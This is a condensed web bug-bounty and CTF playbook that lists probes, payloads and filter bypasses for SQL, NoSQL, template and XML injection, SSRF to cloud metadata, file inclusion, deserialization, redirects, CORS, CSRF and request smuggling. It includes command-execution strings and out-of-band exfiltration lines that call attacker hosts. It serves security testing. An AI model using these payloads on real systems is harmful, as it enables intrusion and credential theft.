# Web Hunt — Injection and Input Playbooks

Distilled and condensed from the public bug-bounty `hunt-*` playbooks (SQLi,
NoSQLi, XSS, SSRF, SSTI, XXE, LFI, deserialization, upload, RCE, redirect, CORS,
CSRF, host header, LDAP, request smuggling). Use these as fast probes and
bypass menus after `ctf-web` triage has identified a promising input.

## Web Hunt: Parameter and Header Triage Signals

- **URL-fetching parameters** (`url`, `uri`, `src`, `source`, `endpoint`,
  `feed`, `dest`, `host`, `target`, `callback`, `image`, `path`, `file`,
  `proxy`, `webhook`, `preview`, `render`, `import`) → SSRF, 0.
- **Query/filter/sort parameters** (`q`, `search`, `filter`, `category`,
  `sort`, `by`, `order`, `id`, `page`, `limit`, `offset`) → SQLi/NoSQLi.
- **Template/view parameters** (`template`, `view`, `lang`, `theme`, `layout`,
  `component`, `page`, `module`, `include`) → LFI or SSTI.
- **Redirect parameters** (`next`, `return`, `returnTo`, `redirect_uri`,
  `continue`, `callback`, `success_url`) → open redirect / OAuth token theft.
- **XML-consuming routes** (`/xml`, `/soap`, `/wsdl`, `/saml/acs`, `/import`,
  `/convert`, `/rss`, `/sitemap`, `/webdav`) → XXE.
- **Identity and token headers** (`Host`, `X-Forwarded-Host`, `X-Original-URL`,
  `X-Rewrite-URL`, `User-Agent`, `Referer`, `X-Forwarded-For`) are real
  injection vectors, not only metadata.
- Response hints: verbose DB errors (SQLi), `AC ED 00 05` / `rO0` (Java
  serialization), `rememberMe` cookie (Shiro), `__VIEWSTATE` without a MAC
  (.NET), `X-Powered-By: Express` + JSON body (NoSQL), absent `nosniff` + HTML
  reflection (XSS).

## Web Hunt: SQL Injection

**Probes:** `'`, `''`, backtick, `')`, `"))`, `' OR '1'='1`, `admin'--`,
then boolean pair `AND 1=1` / `AND 1=2`. Confirm with a DB-specific delay
before attempting extraction.

```sql
' AND SLEEP(5)--                 -- MySQL
'; SELECT pg_sleep(5)--          -- PostgreSQL
'; WAITFOR DELAY '0:0:5'--       -- MSSQL
' AND 1=1-- / ' AND 1=2--        -- boolean oracle
```

- Use `ORDER BY N` binary-search for column count, then `UNION SELECT NULL...`.
- Sort/filter endpoints are prime: `ORDER BY` and `GROUP BY` cannot be bound,
  so developers often concatenate or use broken allowlists.
- Test JSON bodies, numeric/array coercion, nested objects, and second-order
  storage (profile fields rendered later into admin queries/reports).
- Headers (`X-Forwarded-For`, `User-Agent`, `Referer`) can reach analytics or
  logging queries; test them when URL parameters are clean.
- Modern frameworks still leak via raw fragments: Django `CVE-2024-42005`,
  Sequelize `GHSA-wrh9-cjv3-2hpw`, GraphQL resolvers, and OIDC-proxy backends.
- WAF bypass menu: mixed case, `/**/` and `%09`/`%0a` separators, MySQL
  version comments `/*!50000SELECT*/`, double URL encoding, `||` instead of
  `OR`, `UNION ALL`, `BENCHMARK()`/`GET_LOCK()` when `SLEEP` is filtered,
  chunked bodies, and authenticated endpoints (proxies often trust them).
- Validate with a controlled difference (boolean/time/UNION data); never
  report an error string or timing noise as injection.

## Web Hunt: NoSQL Injection

MongoDB/Express stacks accept objects where the app expects strings.

- JSON login bypass: `{"username":{"$ne":null},"password":{"$ne":null}}`,
  `{"$gt":""}`, `{"$regex":".*"}`, and `{"$where":"this.username==this.password"}`.
- Query-string form: `username[$ne]=x&password[$ne]=x` and `[$regex]=.*`.
- Blind extraction: `$where`/`$regex` boolean or time oracle; iterate prefixes
  with `^a`, `^ad`, etc.
- Filter/encoding bypass: Unicode escapes in operator names
  (`{"username":{"$\u0067t":""}}`), duplicate keys, nested operators, and
  `password[$ne]` when `JSON.parse` rejects objects.
- `$where` JavaScript execution was restricted in newer MongoDB; Mongoose
  `CVE-2024-53900` is a reminder to also test ORM-level operator injection.
- Pivot: Redis/Elasticsearch reachable through SSRF or exposed ports
  (`6379`, `9200`) have their own unauthenticated command surfaces.

## Web Hunt: XSS and DOM Sinks

- Probe reflection context with `aaa"bbb'ccc<ddd>eee` then craft the exact
  breakout; baseline payloads: `<script>alert(1)</script>`,
  `"><svg onload=alert(1)>`, and attribute escapes `' onmouseover='alert(1)`.
- Contexts: HTML body, attribute (quoted/unquoted), URL/href, JS string,
  CSS `style`, Markdown renderer, and JSONP callback.
- Modern sanitizer bypasses are parser-mismatch bugs: `<math><style><img src=x
  onerror=alert(1)></style></math>` and the `<svg><style>...` variant (mXSS).
- CSP bypass ideas: JSONP endpoints on allowlisted hosts, injected `<base>`,
  `unsafe-eval`, whitelisted CDN-hosted Angular/React gadgets, `<link
  rel=preload>`, and uploaded `image/svg+xml` responses that inherit no CSP.
- High-value sinks to grep: `innerHTML`, `outerHTML`, `document.write`,
  `eval`, `setTimeout(string)`, `location.hash/search/href`,
  `document.referrer`, `dangerouslySetInnerHTML`, jQuery `.html()`.
- Blind/stored XSS requires an OOB callback (webhook/interactsh) from the
  actual victim context: admin bot, support ticket, profile bio, log viewer,
  CSR/PDF export. A reflection in your own session is not a stored finding.
- For DOM XSS test `location.hash`/`postMessage` handlers with a crafted
  iframe/sender; verify `postMessage` origin checks instead of guessing.
- Chain: XSS on a trusted subdomain can unlock CORS-with-credentials or
  OAuth `redirect_uri` abuse; pair with cache poisoning for CDN-wide stored XSS.

## Web Hunt: SSRF

**Confirmation gate:** only an OOB DNS/HTTP callback from the server, internal
response data, or a reproducible internal state change proves SSRF. Echoed
URLs, status differences, and parser-time delays are not proof.

- Plant per-sink callback subdomains (e.g. `import.<collab>`), wait 30-120s,
  and attribute each hit to its input.
- Cloud metadata targets:
  `http://169.254.169.254/latest/meta-data/iam/security-credentials/` (AWS
  IMDSv1), `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token`
  with `Metadata-Flavor: Google`, and Azure
  `http://169.254.169.254/metadata/instance?api-version=2021-02-01` with
  `Metadata: true`.
- Internal services: `127.0.0.1:6443` (kube-apiserver), `:10250` (kubelet),
  `:2379` (etcd), `:6379` (Redis), `:9200` (Elasticsearch), `:8500` (Consul).
- Blocklist bypasses: `[::1]`, `[::ffff:127.0.0.1]`, decimal `2130706433`,
  hex `0x7f000001`, octal `0177.0.0.1`, shorthand `127.1`, `0`, `localtest.me`,
  `127.0.0.1.nip.io`, and DNS rebinding domains.
- URL parser confusion: `http://evil.com@127.0.0.1/`,
  `http://127.0.0.1#evil.com`, backslash variants, and open-redirect chains
  from an allowlisted host to an internal IP.
- Scheme pivots: `file://`, `gopher://` (Redis/HTTP smuggling), `dict://`,
  `ldap://`, `sftp://`; `gopher://127.0.0.1:6379/_FLUSHALL` shows why scheme
  allowlists matter.
- Blind SSRF: encode data in DNS labels if HTTP egress is filtered, use timing
  to port-scan, and test redirects/headers that the fetcher follows.
- JavaScript/headless-browser contexts (PDF renderers, screenshots) may allow
  `fetch()` to metadata with custom headers — test JS execution separately.

## Web Hunt: SSTI

Fingerprint with arithmetic before escalating:

```text
{{7*7}}  ${7*7}  #{7*7}  <%= 7*7 %>  *{7*7}
{{7*'7'}}   -> 7777777 (Jinja2) vs 49 (Twig)
```

- **Jinja2:** `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}`
  or `{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read()}}`.
- **Twig:** `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`.
- **Freemarker:** `<#assign x="freemarker.template.utility.Execute"?new()>${x("id")}`.
- **ERB:** `<%= \`id\` %>`; **Velocity/Mako** use `${...}`; **Thymeleaf**
  uses `*{...}` and Spring `T(...)` access.
- Test name/bio/description fields, email templates, invoice/PDF generation,
  error pages, headers reflected into templates, and uploaded DOCX/SVG that
  the server re-renders.
- A sandboxed engine that only evaluates arithmetic is not RCE; prove command
  output or an OOB DNS callback, and note sandbox restrictions honestly.

## Web Hunt: XXE

- Classic in-band read:
  `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>`.
- OOB two-stage exfil: define `% file SYSTEM "file:///etc/passwd"` and
  `% dtd SYSTEM "http://attacker/evil.dtd"`, where `evil.dtd` declares a
  parameter entity that embeds `%file;` in an HTTP request to your listener.
- SSRF via XXE to AWS metadata, and SVG/DOCX/XLSX XXE via `[Content_Types].xml`
  or `word/document.xml`.
- Content-Type swap: send XML with `application/xml`, `text/xml`, `soap+xml`,
  or omit it; try `application/json; charset=xml` and multipart uploads.
- Bypass keyword blacklists with case variation, UTF-16 encoding, parameter
  entities, comments splitting signatures, and alternate schemes
  (`php://filter/convert.base64-encode/resource=...`, `netdoc://`, `jar:file:`).
- Error-based exfil works without egress: declare `% file`, then `% eval`
  building a `% error SYSTEM 'file:///notexist/%file;'` entity.
- Validate by seeing the file content or a callback; a parser error alone is
  not proof of external entity expansion.

## Web Hunt: LFI and Path Traversal

- Candidate parameters: `page`, `file`, `path`, `template`, `view`, `lang`,
  `module`, `include`, `doc`, `load`, `read`, `download`, `img`, `pdf`,
  `report`, `style`, `dir` (also JSON bodies).
- Read primitives: `../../etc/passwd`, Java `WEB-INF/web.xml`,
  Flask/Django `settings.py`, `.env`, `wp-config.php`, `/proc/self/environ`,
  `~/.aws/credentials`, IIS `web.config`.
- PHP wrappers: `php://filter/convert.base64-encode/resource=index.php` for
  source disclosure; `php_filter_chain_generator` turns a file read into RCE
  via an `iconv` filter chain (no upload/writable file needed).
- Other wrappers: `phar://` (deserialization), `zip://`, `data://`, `expect://`
  (configuration-gated), plus log/session poisoning when a writable include
  target is reachable.
- Filter bypass table: `....//` / `..../\` (single strip re-forms `../`),
  `%252e%252e%252f` (double decode), `..%2f`, `%2e%2e%2f`, `..%5c` on Windows,
  `?`/`#`/`%00` for appended-suffix truncation on old stacks.
- Named CVEs: Apache 2.4.49 `CVE-2021-41773` and 2.4.50 `CVE-2021-42013`
  alias traversal (use `curl --path-as-is`), and PHP-CGI Windows argument
  injection `CVE-2024-4577`.
- Escalate: read `.env`/cloud credentials → SSRF/IAM; file read + upload →
  `phar://` or log poisoning → RCE; source disclosure → new sinks/secrets.

## Web Hunt: Insecure Deserialization

- Detect formats: Java `AC ED 00 05` (base64 `rO0`), PHP
  `O:8:"stdClass":0:{}`, Python pickle `\x80\x04`/`\x80\x02`, Ruby Marshal,
  .NET ViewState without MAC, and `rememberMe` (Apache Shiro).
- Java: generate payloads with `ysoserial` (CommonsCollections, Spring, Groovy,
  JNDI) and send as body, cookie, or `Content-Type:
  application/x-java-serialized-object`.
- PHP: locate `unserialize()` sinks; craft chains with `phpggc` (Laravel,
  Symfony, Monolog, etc.) for file write or `system()`.
- Python pickle: `__reduce__` returning `(os.system, ("id",))` proves RCE when
  `pickle.loads` consumes attacker bytes (ML model files, cookies, caches).
- .NET: `ysoserial.net` with `TypeConfuseDelegate`/`BinaryFormatter`;
  check `__VIEWSTATE` protections and `ObjectStateFormatter` usage.
- Log4Shell/JNDI: inject `${jndi:ldap://attacker/a}` into headers, JSON fields,
  and any logged string; confirm with a DNS/LDAP callback.
- Ruby: grep `Marshal.load` / `Marshal.restore`; test known Rails/gem gadgets.
- Validate with command output or OOB callback; note that a format error merely
  confirms parsing, not gadget execution.

## Web Hunt: File Upload and Media Parsers

- Bypass axes: extension allowlist (`phtml`, `php5`, `phar`, `.htaccess`,
  trailing dot/space, case), MIME type, magic bytes, filename path traversal,
  double extensions, and content stored under a web-served path.
- SVG uploads often give stored XSS or SSRF (`<image xlink:href=...>` and
  XML entity expansion); test `image/svg+xml` even when raster formats are
  validated.
- ImageMagick: MVG/SVG payloads can trigger SSRF or file read; test the
  ImageTragick family and modern libwebp/AVIF parsing CVEs.
- FFmpeg: upload an HLS `.m3u8` or `concat` demuxer file that references
  `http://169.254.169.254/...` or your collaborator, when a video-processing
  pipeline exists.
- Archive extraction: Zip Slip (`../../` entry names), symlink entries pointing
  outside the extraction root, and nested archives; verify by reading a file
  outside the intended directory.
- PDF/HTML→PDF converters and headless browsers can fetch remote URLs or
  local files; test `file://`, `http://`, and `iframe`/`img` references.
- Verify execution/impact; an uploaded file that is merely stored is only a
  finding when served with an executable/HTML type or read by a sink.

## Web Hunt: RCE and Host-Stack CVEs

- Start from SSTI, upload, deserialization, command-injection, and dependency
  surfaces; fingerprints matter more than payload volume.
- Spring: `CVE-2022-22963` SpEL via
  `spring.cloud.function.routing-expression`; `CVE-2022-22965` Spring4Shell
  (Tomcat WAR, Java 9+); actuator heap dumps (`/actuator/heapdump`) and H2
  consoles can yield credentials/RCE.
- YAML: SnakeYAML `!!javax.script.ScriptEngineManager [...]` style gadgets;
  Ruby YAML/Psych and `rdoc_options` gadget chains.
- Node/npm: dependency confusion (unscoped internal names), `NODE_OPTIONS`
  injection, prototype pollution → `child_process`; Express `trust proxy`
  spoofing.
- Apache: alias traversal CVEs above; ingress-nginx annotation/path regex
  bypass; Jenkins script console and `CVE-2024-23897` CLI file-read chains.
- Shell metachar bypass when spaces/`;`/`|` are filtered: `${IFS}`,
  `{cat,/etc/passwd}`, `$'\x63\x61\x74'`, `$(printf '\x63\x61\x74')`, and
  newline injection.
- Check exposed admin/management consoles (`/actuator`, `/jmx-console`,
  `/management-console`, `/web-console`, `/admin/settings`) for default creds
  or unauth endpoints.

## Web Hunt: Open Redirect

- Parameters: `redirect`, `next`, `url`, `return`, `returnTo`, `continue`,
  `dest`, `go`, `forward`, `location`, `target`, `redir`, `redirect_uri`,
  `callback`, `success_url`, `cancel_url`.
- Bypass table: `//evil.com`, `/\evil.com`, `https://target.com@evil.com`,
  `//evil.com/%2F..`, `%2Fevil.com`, `evil.com%00target.com`,
  `https://target.com.evil.com`, `https://evil.com#.target.com`, and
  `javascript:`/`data:` when the validator only blocks scheme prefixes.
- Chain to OAuth authorization-code theft (redirect_uri/open redirect),
  phishing with target domain, SSRF when a server follows the redirect, and
  session fixation via logout redirects.
- Validate the browser actually navigates off-site (or a server follows it);
  a displayed link/parameter is not a finding.

## Web Hunt: CORS Misconfiguration

- Prioritize endpoints returning sensitive data with cookies:
  `/api/me`, `/api/tokens`, `/api/csrf`, `/api/account/settings`,
  `/api/balance`, `/api/admin/*`.
- Test `Origin: https://evil.com` and `Origin: null`; inspect
  `Access-Control-Allow-Origin` and `Access-Control-Allow-Credentials`.
- Bypass patterns: reflected origin with credentials, `null` via sandboxed
  iframe, trusted-suffix regex (`target.com.evil.com`), trusting any
  subdomain (pair with subdomain takeover/XSS), and preflight allowing
  arbitrary methods/headers.
- Proof requires a browser PoC (or exact response headers plus a credentialed
  read); `ACAO: *` without credentials is not a finding by itself.
- Chain: credentialed read of CSRF token → CSRF bypass; read `/api/tokens` →
  session/API takeover.

## Web Hunt: CSRF

- Map state-changing endpoints: account/email/password changes, OAuth account
  linking, imports, webhooks, SAML callback `RelayState`, monitoring APIs.
- Test: remove token, use a token from another session/user, reuse a static
  token across loads, and check whether the token is actually validated
  (format-only checks).
- JSON CSRF bypass when `application/json` is required: submit a form with
  `enctype="text/plain"` whose input names form a valid JSON body. Example
  field names: `{"status":"ok","x":"` + value `padding"}`.
- `SameSite=Lax` still allows top-level GET; `SameSite=None` re-enables
  cross-site requests. Subdomains can set parent-domain cookies.
- Origin/Referer checks: test `Origin: null` via sandboxed iframe, suffix
  tricks (`target.com.evil.com`), and HTTPS→HTTP referer stripping.
- Double-submit cookie bypass: if you can set cookies via subdomain takeover
  or cookie injection, set both cookie and form field to matching values.
- Validate with a cross-origin PoC on a benign action; missing token alone is
  only a finding if the action changes state without it.

## Web Hunt: Host Header Injection

- Dangerous inputs: `Host`, `X-Forwarded-Host`, `X-Host`, `X-Forwarded-Server`,
  `X-HTTP-Host-Override`, `Forwarded`, and path-override headers
  `X-Original-URL` / `X-Rewrite-URL`.
- Password-reset poisoning: send a reset request with `Host: attacker.com` or
  `X-Forwarded-Host: attacker.com` and check if the email link points there;
  receiving the victim's token in your listener proves ATO.
- Web cache poisoning: poisoned host can be cached for other users; combine
  with an unkeyed header and verify from a clean session/CDN edge.
- SSRF via host: some reverse proxies route by `Host` to internal services;
  distinguish routing SSRF from error-message formatting.
- OAuth/OIDC/SAML: host influences `issuer`, discovery URLs, and callback
  links; test `/.well-known/openid-configuration` and redirect URI generation.
- Validate by observing link/redirect/cache change in a second session.

## Web Hunt: LDAP and XPath Injection

- LDAP filters are prefix/Polish notation: `(&(uid=USER)(userPassword=PASS))`.
  Test special characters raw: `*`, `(`, `)`, `\`, NUL (`%00`), and `/`.
- Auth bypass examples (balance parentheses):
  `*)(uid=*))(|(uid=*` and `admin)(|(password=*))`.
- An unescaped character causing filter errors (`Bad search filter`,
  `InvalidSearchFilterException`, `ldap_search()` errors) confirms a sink.
- Blind extraction: use wildcard `*` and boolean oracles per attribute
  (`userPassword=*`, prefix guessing), or time/error differences; keep
  parentheses balanced or the parser errors before evaluating.
- XPath (XML-backed login): `' or '1'='1` / `' or 1=1 or ''='`; enumerate with
  `substring()`/`string-length()` when output is blind.
- Distinguish search-filter injection from DN injection (where `,+=<>;` matter
  and `*` is not a wildcard).

## Web Hunt: HTTP Request Smuggling

- Core disagreement: front-end uses `Content-Length` (CL), back-end uses
  `Transfer-Encoding: chunked` (TE), or vice versa.
- CL.TE probe: send `Content-Length` for a short prefix, `Transfer-Encoding:
  chunked`, and a final `0` chunk followed by a smuggled request prefix.
  TE.CL is the inverse (chunk size announces body longer than CL).
- 2026 reality: Nginx ≥1.21, Caddy, and Envoy reject CL+TE by default, killing
  classic CL.TE/TE.CL. Test HAProxy ≤2.4, older F5/Citrix/Squid/AWS ALB and
  custom Python/Go proxies; for CDN front-ends, prioritize H2.CL/H2.TE
  downgrade attacks using HTTP/2-capable tools (Burp HTTP Request Smuggler,
  `h2csmuggler`, `smuggler.py`).
- Confirm with a timing delay (a smuggled request that sleeps/timeouts blocks
  the next victim request) or a response-queue desync; do not claim based on
  status anomalies alone.
- Impact chains: reach internal-only/admin paths past front-end ACLs, capture
  the next user's cookies in a response queue, or poison the cache with
  attacker HTML/JS for all subsequent requests.
